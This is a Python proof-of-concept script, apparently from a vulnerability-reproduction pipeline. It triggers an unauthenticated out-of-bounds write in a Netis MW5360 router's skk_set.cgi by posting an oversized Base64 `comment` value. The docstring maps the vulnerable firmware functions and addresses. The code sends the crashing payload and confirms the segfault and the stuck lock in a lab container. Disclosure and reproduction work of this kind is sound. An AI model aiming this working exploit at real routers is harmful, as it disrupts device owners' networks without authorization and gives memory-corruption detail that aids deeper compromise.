#!/usr/bin/env python3
"""VULN-mw5360-23 — Netis Systems MW5360 V1.0.1.7563 out-of-bounds write via
the skk_set.cgi urlFilterList `comment` (and `url`) form value after
Base64decode (CWE-787/CWE-120).

netis.cgi dispatches skk_set.cgi to skk_set (0x419790) -> loop_set (0x4193b4)
over the 20-byte-entry CGI_SET_FUNC_MAP (0x43b2a0).  The `urlFilterList` entry
(0x43b570) has f1..f4 = 0, so loop_set falls through to setTblList (0x41653c).

setTblList reads `wl_idx` (0x416560).  When it is absent (this PoC never sends
it) it calls, unconditionally:

    loop_setTbl(params, entry, mib_table /* 0x43d5d8 */, pMib /* *0x43b8e0 */)
                                                       0x4165f0..0x416618

loop_setTbl (0x41552c) walks mib_table: 0x44-byte entries
{name@+4, funcs@+0x10, type@+0x2c, offset@+0x30, size@+0x38, stride@+0x3a,
 sub@+0x3c}.  For the `comment` / `url` descriptors type == 16 (Base64 string)
the branch at 0x416020 does:

    Base64decode($fp+0x40, value)      0x416020..0x416030   (0x100-byte stack
                                        buffer, memset at 0x415550)
    strcpy(pMib + descriptor.offset, $fp+0x40)   0x416058..0x416064

No bounds check on either call.  The decoded comment is written with strcpy
into the fixed-size MIB record field; the field is 32 bytes (0x20):

  * decoded comment = 32 bytes -> ["SUCCESS"];  decoded = 33 bytes -> the byte
    at comment+32 (the following `rule` field) becomes 'I' (73), observed in
    the skk_get.cgi url_filter JSON -> out-of-bounds write proven;
  * growing the decoded comment further overwrites `rule`, `url`, `day`,
    `time` (decoded 170 -> day/time already read back as garbage 0x4949);
  * decoded 175..220 -> CGI dies, qemu reports "uncaught target signal 11";
  * decoded 230/240/250 -> CGI dies and the binary's own segv_handler
    (0x407190) logs "./skk_set.cgi(segv_handler+0x40)[0x4071d0]".
    (qemu -d in_asm on the 175-byte crash shows the last guest block inside
    libc malloc at libc+0x296e8 — the OOB write corrupts memory the process
    later mallocs through.)

This is NOT CVE-2026-152159 (which is loop_setTbl's IP-address branch,
0x415f8c strcpy into the 0x100 stack buffer) and NOT VULN-mw5360-06/22
(portfw_check's own stack buffers): here the overflow is loop_setTbl's
Base64 (type 16) branch writing into the pMib MIB record, reached through
the `urlFilterList` descriptor table.

Checks in this PoC (all must hold for PASS):
  1. baseline: /var/log/boa.log has no segv_handler line;
  2. unauthenticated context: skk_get.cgi routerState reports login_flag=0
     (no Cookie was ever sent);
  3. control 1: comment = base64("ok") (2 decoded bytes) -> 200 ["SUCCESS"],
     no segv_handler line;
  4. control 2: comment = "A"*320 (valid base64 that decodes to 240 NUL bytes)
     -> ["SUCCESS"], no segv_handler line.  240 NULs sit in the same
     0x100-byte stack buffer as the trigger but strcpy() sees an empty C
     string, so only the tiny decoded input does not overflow — proof that
     the write is the unbounded strcpy of the decoded string, not the decode;
  5. trigger: comment = base64("I"*240) (320 b64 chars, 240 decoded bytes)
     does NOT return ["SUCCESS"] (HTTP 200 + empty body: the CGI dies);
  6. trigger: boa.log gains "./skk_set.cgi(segv_handler+0x40)[0x4071d0]";
  7. post-crash state: the next ordinary skk_set.cgi request returns ["LOCK"];
  8. boa itself is still alive (GET /login.html -> 200).

The same type-16 branch also handles `url`: url = base64("I"*240) with a
short comment crashes the CGI too (observed: HTTP 200 empty body + qemu
"uncaught target signal 11"; no segv_handler line), so `url` is the same
unbounded strcpy on a different MIB field.

Observation of /var/log/boa.log uses `docker exec` on the lab container found
through the published port.  That is a lab-only observation helper; on a real
device the segfault is the same.

Usage:
    python3 poc/vuln-mw5360-23-oobw-urlfilter-comment.py --target http://127.0.0.1:56222
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-23-oobw-urlfilter-comment.py --target 127.0.0.1 --port 56222
"""
import argparse
import base64
import json
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SEGV_MARK = "skk_set.cgi(segv_handler"
CONTROL1_DECODED = 2        # b"ok"
TRIGGER_DECODED = 240       # 0x320 b64 chars; > 0x100 stack buffer? no: fits;
                            # but 240 > the 32-byte MIB comment field
NUL_CONTROL_B64 = "A" * 320  # base64 of 240 NUL bytes
CONTROL_URL = base64.b64encode(b"abc").decode()


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, text=True, timeout=15)
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def boa_log(container):
    _, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return out


def b64(data: bytes) -> str:
    return base64.b64encode(data).decode()


def urlf_post(base, comment_value, url_value=CONTROL_URL, timeout=10):
    """POST the urlFilterList=add request."""
    params = {
        "mode_name": "skk_set",
        "app": "url_filter",
        "wl_link": "0",
        "urlFilterList": "add",
        "urlFilterList_set": "add",
        "url": url_value,
        "day": "1,2,3,4,5,6,7",
        "time": "0,0,23,59",
        "comment": comment_value,
    }
    data = urllib.parse.urlencode(params).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline: no segv record yet -------------------------------------
    log0 = boa_log(container)
    n0 = log0.count("segv_handler")
    checks.add("baseline: boa.log has no segv_handler line", n0 == 0,
               f"segv_count={n0}")

    # --- 2. unauthenticated context -----------------------------------------
    st, body = http_request(f"{base}{STATE_QUERY}")
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 3. control 1: 2 decoded bytes -> SUCCESS, no crash ------------------
    st, body = urlf_post(base, b64(b"ok"))
    checks.add("control: comment=base64('ok') -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body,
               f"HTTP {st} body={body[:80]!r}")
    log1 = boa_log(container)
    n1 = log1.count("segv_handler")
    checks.add("control: short comment adds no segv_handler to boa.log", n1 == n0,
               f"segv_count {n0}->{n1}")

    # --- 4. control 2: 240 decoded NUL bytes -> SUCCESS (strcpy sees "") -----
    st, body = urlf_post(base, NUL_CONTROL_B64)
    checks.add("control: comment='A'*320 (decodes to 240 NUL bytes) -> [\"SUCCESS\"] "
               "(decoded NULs truncate the strcpy)",
               st == 200 and '"SUCCESS"' in body,
               f"HTTP {st} body={body[:80]!r}")
    log2 = boa_log(container)
    n2 = log2.count("segv_handler")
    checks.add("control: NUL-decoding payload adds no segv_handler to boa.log",
               n2 == n1, f"segv_count {n1}->{n2}")

    # --- 5. trigger: 240 decoded 'I' bytes overflows the 32-byte field --------
    st, body = urlf_post(base, b64(b"I" * TRIGGER_DECODED))
    checks.add("trigger: comment=base64('I'*240) does not return [\"SUCCESS\"] "
               "(CGI dies mid-request)",
               not (st == 200 and '"SUCCESS"' in body),
               f"HTTP {st} body={body[:80]!r}")

    # --- 6. trigger evidence: segv_handler line in boa.log -------------------
    log3 = boa_log(container)
    n3 = log3.count("segv_handler")
    tail = " | ".join(log3.strip().splitlines()[-2:])
    checks.add("trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV)",
               n3 > n2 and SEGV_MARK in log3,
               f"segv_count {n2}->{n3} tail={tail[:200]}")

    # --- 7. post-crash state: the dead CGI left the global lock behind -------
    st, body = urlf_post(base, b64(b"ok"))
    checks.add("post-crash: next skk_set.cgi request returns [\"LOCK\"]",
               st == 200 and '"LOCK"' in body,
               f"HTTP {st} body={body[:80]!r}")

    # --- 8. boa is still alive ------------------------------------------------
    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200,
               f"HTTP {st}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi urlFilterList=add "
          "comment=base64('I'*240) crashed netis.cgi in loop_setTbl's Base64 "
          "(type 16) branch: Base64decode then strcpy into the 32-byte pMib "
          "urlFilterList comment field -> HTTP 200 empty body, boa.log gained "
          "'./skk_set.cgi(segv_handler+0x40)[0x4071d0]', next request -> "
          "[\"LOCK\"]; control comment=base64('ok') -> [\"SUCCESS\"] and "
          "comment='A'*320 (240 NUL) -> [\"SUCCESS\"], no segv; "
          f"login_flag={lf}")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
